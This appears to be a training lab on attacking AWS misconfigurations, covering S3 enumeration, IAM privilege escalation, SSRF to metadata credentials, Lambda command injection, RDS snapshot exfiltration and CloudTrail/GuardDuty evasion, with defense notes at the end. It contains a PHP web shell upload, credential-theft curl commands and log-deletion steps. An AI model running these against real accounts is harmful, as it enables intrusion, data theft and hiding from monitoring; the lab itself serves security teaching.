# Cloud Hacking (AWS) — Lab

## Overview

Cloud misconfigurations are the #1 source of data breaches: S3 buckets leaking data, IAM privilege escalation paths, metadata services that spill credentials. All labs against your **own AWS account** (use a throwaway account — free tier is fine).

---

## 1. Set Up a Vulnerable AWS Environment

```bash
# CloudGoat — purposely vulnerable AWS scenarios
git clone https://github.com/RhinoSecurityLabs/cloudgoat.git
cd cloudgoat
pip install -r requirements.txt

# Configure AWS credentials (throwaway account)
aws configure

# Deploy vulnerable scenarios
python3 cloudgoat.py create iam_privesc_by_attachment
python3 cloudgoat.py create ec2_ssrf
python3 cloudgoat.py create s3_bucket_breach

# Get start info for a scenario
python3 cloudgoat.py create ec2_ssrf -c '{"profile":"default"}'
# Shows the attack path: vulnerable EC2 -> SSRF -> metadata -> creds
```

**Alternative playgroud**: `flaws.cloud` and `flaws2.cloud` by Scott Piper — free, hosted vulnerable AWS environments you can attack directly via browser and aws cli. No account needed — just sign up and follow the challenges.

---

## 2. S3 Bucket Enumeration

S3 buckets are the most common data leak source. Enumerate them methodically.

### Permutation-based enumeration

```bash
# Known patterns for a company "example"
for name in example example-dev example-prod example-backup \
            example-logs example-data example-assets example-uploads \
            example-staging example-test example-media example-static; do
    aws s3 ls s3://$name --no-sign-request 2>/dev/null && echo "[OPEN] $name"
done

# Using slurp (S3 bucket permutator)
git clone https://github.com/0xbharath/slurp.git
cd slurp
pip install -r requirements.txt
python3 slurp.py --domain example.com
```

### Automated bucket scanners

```bash
# S3Scanner
git clone https://github.com/sa7mon/S3Scanner.git
cd S3Scanner
pip install -r requirements.txt
python3 s3scanner.py --bucket example-dev --dump
python3 s3scanner.py scan --buckets-file buckets.txt

# lazys3 — Ruby-based S3 enumerator
gem install lazys3
lazys3 example.com
```

### Check bucket policies and ACLs

```bash
# Try no-sign-request (anonymous read)
aws s3 ls s3://example-dev --no-sign-request
aws s3 cp s3://example-dev/secrets.txt . --no-sign-request

# Check if bucket allows anyone to list objects
aws s3api get-bucket-acl --bucket example-dev --no-sign-request 2>/dev/null

# Check bucket policy
aws s3api get-bucket-policy --bucket example-dev 2>/dev/null | jq -r '.Policy' | jq .

# Sync entire bucket if open
aws s3 sync s3://example-dev/ ./dump/ --no-sign-request
```

### Look for writable buckets

```bash
# Upload test file (if bucket allows anonymous write)
echo "test" > test.txt
aws s3 cp test.txt s3://example-dev/test.txt --no-sign-request

# If writable, can potentially host malware / web shells
echo '<?php system($_GET["c"]); ?>' > shell.php
aws s3 cp shell.php s3://example-static/shell.php --no-sign-request
```

---

## 3. IAM Enumeration

### Basic enumeration

```bash
# Enumerate IAM users
aws iam list-users --query 'Users[].UserName' --output table

# Check for users with console access (login profiles)
aws iam list-users --query 'Users[?PasswordLastUsed].UserName'

# List access keys for a specific user
aws iam list-access-keys --user-name admin

# Check last-used dates (to find stale keys)
aws iam get-access-key-last-used --access-key-id AKIA...

# List roles and their trust policies
aws iam list-roles --query 'Roles[].RoleName' --output table
aws iam list-attached-role-policies --role-name SomeRole

# Get inline policies on a role
aws iam list-role-policies --role-name SomeRole
aws iam get-role-policy --role-name SomeRole --policy-name InlinePolicyName

# List all policies (Local = custom, AWS = managed)
aws iam list-policies --scope Local
aws iam get-policy-version --policy-arn arn:aws:iam::123456789012:policy/CustomAdmin --version-id v1
```

### enumerate-iam tool

```bash
# Fast IAM enumeration — tries every API call and reports what works
git clone https://github.com/andresriancho/enumerate-iam.git
cd enumerate-iam
pip install -r requirements.txt

# Enumerate own permissions
python3 enumerate-iam.py --access-key AKIA... --secret-key ...

# Or use current credentials
python3 enumerate-iam.py
```

---

## 4. IAM Privilege Escalation Paths

Real, documented escalation paths. Each requires a specific permission.

### iam:PassRole → EC2 Admin

```bash
# If you can pass a high-privilege role to an EC2 instance
aws ec2 run-instances \
  --image-id ami-0c55b159cbfafe1f0 \
  --instance-type t2.micro \
  --iam-instance-profile Name=AdminRole \
  --subnet-id subnet-xxx \
  --key-name mykey
# SSH into instance -> curl metadata -> get AdminRole credentials
```

### iam:CreateAccessKey on a privileged user

```bash
# Create a new access key for an admin user
aws iam create-access-key --user-name admin
# Use the returned AccessKeyId and SecretAccessKey
export AWS_ACCESS_KEY_ID=AKIA...
export AWS_SECRET_ACCESS_KEY=...
aws sts get-caller-identity  # Verify escalated identity
```

### iam:UpdateAssumeRolePolicy on a privileged role

```bash
# Modify the trust policy of a role to let your user assume it
aws iam update-assume-role-policy \
  --role-name AdminRole \
  --policy-document file://trust-policy.json
# trust-policy.json allows YOUR user ARN to assume AdminRole

aws sts assume-role --role-arn arn:aws:iam::123456789012:role/AdminRole --role-session-name pwned
```

### iam:SetDefaultPolicyVersion

```bash
# If you can set a policy version, roll back to a previous permissive version
aws iam set-default-policy-version \
  --policy-arn arn:aws:iam::123456789012:policy/Restrictive \
  --version-id v1
```

### iam:PutUserPolicy / iam:PutRolePolicy / iam:AttachUserPolicy

```bash
# Directly attach AdministratorAccess to yourself
aws iam attach-user-policy \
  --user-name myuser \
  --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
```

### iam:CreateLoginProfile

```bash
# If you can create a login profile for an admin user who doesn't have console access
aws iam create-login-profile --user-name admin --password 'Pwned1234!' --no-password-reset-required
```

### iam:UpdateLoginProfile

```bash
# Change password of an admin with existing console access
aws iam update-login-profile --user-name admin --password 'NewPwn3d!' --no-password-reset-required
```

---

## 5. Pacu — AWS Exploitation Framework

```bash
git clone https://github.com/RhinoSecurityLabs/pacu.git
cd pacu
pip install -r requirements.txt
python3 pacu.py

# Pacu session commands:
> set_keys                          # Use access key + secret
> whoami                            # Verify identity
> run iam__enum_users_roles_policies    # Full IAM enum
> run iam__enum_permissions             # What can you do?
> run iam__privesc_scan                 # Check all escalation paths
> run ec2__enum                         # EC2, EBS, snapshots
> run s3__enum                          # Buckets + public detection
> run lambda__enum                      # List functions, env vars
> run cloudtrail__enum                  # Trail configuration
> run lightsail__enum                   # Lightsail instances
> run inspector__enum                   # Vulnerabilities found

# Data persists in ~/.local/share/pacu/ by default — encrypted
```

---

## 6. EC2 Metadata Service — SSRF to Credentials

### SSRF attack (from vulnerable web app)

```bash
# If app has SSRF, hit the metadata endpoint
curl http://169.254.169.254/latest/meta-data/
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME

# Response contains:
# { "AccessKeyId": "...", "SecretAccessKey": "...", "Token": "...", "Expiration": "..." }

export AWS_ACCESS_KEY_ID=...
export AWS_SECRET_ACCESS_KEY=...
export AWS_SESSION_TOKEN=...

aws sts get-caller-identity
aws s3 ls
```

### IMDSv2 (token-based) behavior

```bash
# IMDSv2 requires a PUT to get a token first
# Hop limit = 1 means only requests from the instance itself work

# From within the EC2 instance (normal operation):
TOKEN=$(curl -X PUT http://169.254.169.254/latest/api/token \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME

# SSRF bypass: if hop limit > 1 AND app allows PUT + custom headers
# Most SSRF is GET-only though, so IMDSv2 is effective
```

### CloudGoat ec2_ssrf scenario walkthrough

```bash
# CloudGoat gives you a vulnerable EC2 instance
# 1. Find the EC2 public IP (from CloudGoat output)
# 2. Visit http://<IP>/latest/meta-data/iam/security-credentials/
# 3. Get the role name, then get credentials
# 4. Use them to enumerate S3, Lambda, etc.
```

---

## 7. Lambda Enumeration and Abuse

```bash
# List Lambda functions
aws lambda list-functions --region us-east-1 --query 'Functions[].FunctionName'

# Get function configuration (env vars, role, VPC)
aws lambda get-function --function-name MyFunction
aws lambda get-function-configuration --function-name MyFunction \
  --query 'Environment.Variables'

# Get function code (download the zip)
aws lambda get-function --function-name MyFunction --query 'Code.Location' \
  | xargs curl -o function.zip

# Invoke a function (if you have permissions)
aws lambda invoke --function-name MyFunction --payload '{"key":"value"}' output.json

# Check function's IAM role
aws lambda get-function-configuration --function-name MyFunction \
  --query 'Role'  # e.g. arn:aws:iam::123456789012:role/LambdaExecRole

# List event source mappings (triggers)
aws lambda list-event-source-mappings --function-name MyFunction
```

### Lambda command injection scenario

If an app passes unsanitized user input to a Lambda (e.g., via API Gateway), the Lambda function might execute it:

```python
# Example vulnerable Lambda handler
import subprocess, os

def lambda_handler(event, context):
    cmd = event['queryStringParameters']['cmd']
    output = subprocess.check_output(cmd, shell=True)
    return {'statusCode': 200, 'body': output}
```

From attacker's perspective (if this Lambda is HTTP-triggered via API Gateway):

```bash
curl "https://api-id.execute-api.us-east-1.amazonaws.com/prod?cmd=env"
curl "https://api-id.execute-api.us-east-1.amazonaws.com/prod?cmd=cat%20/etc/passwd"
curl "https://api-id.execute-api.us-east-1.amazonaws.com/prod?cmd=aws%20sts%20get-caller-identity"
```

---

## 8. RDS / DynamoDB Enumeration

```bash
# RDS
aws rds describe-db-instances --query \
  "DBInstances[?PubliclyAccessible==\`true\`].[DBInstanceIdentifier,Endpoint.Address,Engine]"

# RDS snapshots
aws rds describe-db-snapshots --snapshot-type manual
aws rds describe-db-cluster-snapshots

# Share a snapshot to your account (exfiltrate data)
aws rds modify-db-snapshot-attribute \
  --db-snapshot-identifier production-snapshot \
  --attribute-name restore \
  --values-to-add YOUR_ACCOUNT_ID

# DynamoDB tables
aws dynamodb list-tables
aws dynamodb scan --table-name Users --limit 50

# Check for exported S3 backups of DynamoDB
aws dynamodb list-exports
```

---

## 9. CloudTrail & GuardDuty Evasion

```bash
# Stop CloudTrail logging (if you have permissions)
aws cloudtrail stop-logging --name trail-name

# Disable GuardDuty
aws guardduty list-detectors
aws guardduty delete-detector --detector-id <id>

# Delete specific log files from the CloudTrail S3 bucket
# Find the log entry for your IP/action
aws cloudtrail lookup-events --lookup-attributes \
  AttributeKey=EventName,AttributeValue=CreateAccessKey

# If you know the CloudTrail S3 bucket:
aws s3 rm s3://trail-bucket/AWSLogs/ACCOUNT/CloudTrail/us-east-1/2024/01/01/xxx.json.gz

# But note: CloudTrail logs to S3 can have versioning + MFA delete
# Better approach: don't get caught — avoid destructive actions in prod
```

---

## 10. Security Audit with ScoutSuite

```bash
pip install scoutsuite
scout aws --profile default --report-dir scout-report
# Opens a web report with all misconfigurations
# Covers: IAM, S3, EC2, RDS, Lambda, CloudTrail, GuardDuty, VPC, etc.
```

---

## 11. Full Lab Script

```bash
#!/bin/bash
# AWS security lab — run against your own account
PROFILE=${1:-default}

echo "========================================="
echo "AWS Security Lab — Profile: $PROFILE"
echo "========================================="

echo -e "\n[1] Whoami:"
aws sts get-caller-identity --profile $PROFILE 2>/dev/null

echo -e "\n[2] Account password policy:"
aws iam get-account-password-policy --profile $PROFILE 2>/dev/null | jq '.PasswordPolicy'

echo -e "\n[3] IAM Users (with console access):"
aws iam list-users --profile $PROFILE --query 'Users[?PasswordLastUsed].UserName' 2>/dev/null

echo -e "\n[4] IAM Roles:"
aws iam list-roles --profile $PROFILE --query 'Roles[].RoleName' 2>/dev/null \
  | jq -r '.[]'

echo -e "\n[5] S3 Buckets (checking public access):"
aws s3 ls --profile $PROFILE 2>/dev/null | awk '{print $3}' | while read b; do
    if aws s3api get-public-access-block --bucket "$b" --profile $PROFILE 2>/dev/null \
       | jq -e '.PublicAccessBlockConfiguration | (.BlockPublicAcls != true or .BlockPublicPolicy != true)' >/dev/null 2>&1; then
        echo "  PERMISSIVE: $b"
    fi
done

echo -e "\n[6] EC2 Instances:"
aws ec2 describe-instances --profile $PROFILE --query \
  'Reservations[].Instances[].[InstanceId,State.Name,PublicIpAddress]' 2>/dev/null \
  | jq -r '.[] | @tsv'

echo -e "\n[7] Security Groups (0.0.0.0/0 inbound):"
aws ec2 describe-security-groups --profile $PROFILE --query \
  "SecurityGroups[?IpPermissions[?IpRanges[?CidrIp=='0.0.0.0/0']]].GroupName" 2>/dev/null \
  | jq -r '.[]'

echo -e "\n[8] Lambda Functions:"
aws lambda list-functions --profile $PROFILE --query 'Functions[].FunctionName' 2>/dev/null \
  | jq -r '.[]'

echo -e "\n[9] RDS Instances (public):"
aws rds describe-db-instances --profile $PROFILE --query \
  "DBInstances[?PubliclyAccessible==\`true\`].[DBInstanceIdentifier,Endpoint.Address]" 2>/dev/null \
  | jq -r '.[] | @tsv'

echo -e "\n[10] CloudTrail Status:"
aws cloudtrail describe-trails --profile $PROFILE --query \
  'trailList[?IsMultiRegionTrail==`true`].[Name,IsLogging]' 2>/dev/null \
  | jq -r '.[] | @tsv'

echo -e "\n[+] Lab complete."
```

---

## Tools Summary

| Tool | Purpose |
|---|---|
| `aws cli` | AWS API interaction |
| `Pacu` | AWS exploitation framework (enum, privesc, exploit) |
| `ScoutSuite` | Multi-cloud security audit |
| `CloudGoat` | Vulnerable AWS scenarios for practice |
| `S3Scanner` | S3 bucket enumeration + dump |
| `slurp` | S3 bucket permutator |
| `enumerate-iam` | Brute-force IAM permissions check |
| `weirdAAL` | AWS attack library (enum, privesc, persistence) |

---

## Defense Notes

- **S3 block public access** at account level — prevents accidental bucket exposure
- **Enable IMDSv2** (`metadata_options.http_tokens = "required"`) on all EC2 — prevents SSRF credential theft
- **Never use root access keys** — create per-service IAM roles
- **IAM Access Analyzer** — identifies resources shared with external entities
- **CloudTrail** in all regions, log to separate account with immutable S3 bucket
- **SCP (Service Control Policies)** — deny dangerous actions at org level
- **GuardDuty** — detects anomalous API calls, cryptocurrency mining, data exfiltration
- **AWS Config** — track resource configuration changes
- After this lab: run `scout aws` against your own account and review every finding
